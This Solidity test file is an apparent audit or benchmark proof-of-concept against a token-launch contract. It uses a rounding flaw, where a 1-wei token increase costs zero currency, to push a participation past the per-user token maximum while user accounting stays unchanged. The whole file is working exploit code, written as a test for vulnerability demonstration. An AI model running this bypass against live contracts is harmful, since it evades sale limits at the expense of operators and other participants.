// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;
import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";

contract Exploit_259_L11_r1 is ExhibitHarness {
    bytes32 constant NEW_ID = "newParticipationId0000000000000a";

    function _setup() private {
        // group with non-1:1 price: 0.5 currency per token
        _setupLaunchGroup();
        vm.startPrank(manager);
        launch.setLaunchGroupCurrency(
            testLaunchGroupId,
            address(currency),
            CurrencyConfig({tokenPriceBps: 5 * 10 ** 17, isEnabled: true})
        );
        vm.stopPrank();

        // user1 participates at the per-user max: 3000e18 tokens
        ParticipationRequest memory r = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: testLaunchParticipationId,
            userId: testUserId,
            userAddress: user1,
            tokenAmount: 3000 * 10 ** launch.tokenDecimals(),
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(r));
        vm.startPrank(user1);
        currency.approve(address(launch), _getCurrencyAmount(testLaunchGroupId, address(currency), r.tokenAmount));
        launch.participate(r, sig);
        vm.stopPrank();
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _setup();

        _attacker(user1);
        _victim(address(launch));

        // update increasing token amount by 1 wei: additionalCurrencyAmount = floor(5e17*1/1e18) = 0
        UpdateParticipationRequest memory u = UpdateParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            prevLaunchParticipationId: testLaunchParticipationId,
            newLaunchParticipationId: NEW_ID,
            userId: testUserId,
            userAddress: user1,
            tokenAmount: 3000 * 10 ** launch.tokenDecimals() + 1,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(u));
        bytes memory data = abi.encodeCall(Launch.updateParticipation, (u, sig));

        bool ok = _bypass("update above maxTokenAmountPerUser via zero-rounding currency delta", address(launch), data);
        assertTrue(ok, "bypass failed");

        ParticipationInfo memory info = launch.getParticipationInfo(NEW_ID);
        uint256 max = launch.getLaunchGroupSettings(testLaunchGroupId).maxTokenAmountPerUser;
        assertTrue(info.tokenAmount > max, "token amount not above per-user max");
        assertEq(
            launch.getUserTokensByLaunchGroup(testLaunchGroupId, testUserId),
            1500 * 10 ** launch.tokenDecimals(), // unchanged currency-based accounting
            "user token accounting unchanged despite larger allocation"
        );
    }
}
